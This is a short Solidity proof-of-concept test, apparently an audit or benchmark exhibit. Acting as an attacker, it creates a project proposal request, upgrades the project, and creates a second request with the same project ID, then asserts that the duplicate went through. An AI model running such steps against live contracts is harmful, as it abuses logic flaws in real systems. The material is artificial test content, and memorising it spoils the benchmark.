// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_211_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(123));

        vm.startPrank(attacker);

        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid, "a", "x");
        require(req1 != bytes32(0), "first proposal failed");

        blueprint.upgradeProject(pid);

        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid, "a", "x");

        vm.stopPrank();

        assertTrue(req2 != bytes32(0), "second proposal request blocked");
        assertEq(blueprint.totalProposalRequest(), 2, "total proposal requests not incremented twice");
    }
}
